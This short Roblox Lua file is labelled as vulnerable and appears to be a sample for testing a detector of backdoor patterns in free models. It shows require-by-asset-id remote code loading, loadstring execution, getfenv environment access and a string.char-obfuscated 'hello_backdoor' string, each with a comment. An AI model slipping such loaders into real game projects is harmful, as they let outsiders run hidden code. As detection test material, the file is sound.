-- VULNERABLE: a grab-bag of classic free-model backdoor patterns.
local remote = require(2855605040) -- require by asset id = remote code
local run = loadstring("return 1 + 1") -- arbitrary code execution
local env = getfenv(1) -- environment manipulation / obfuscation
local hidden = string.char(104, 101, 108, 108, 111, 95, 98, 97, 99, 107, 100, 111, 111, 114)

return { remote = remote, run = run, env = env, hidden = hidden }
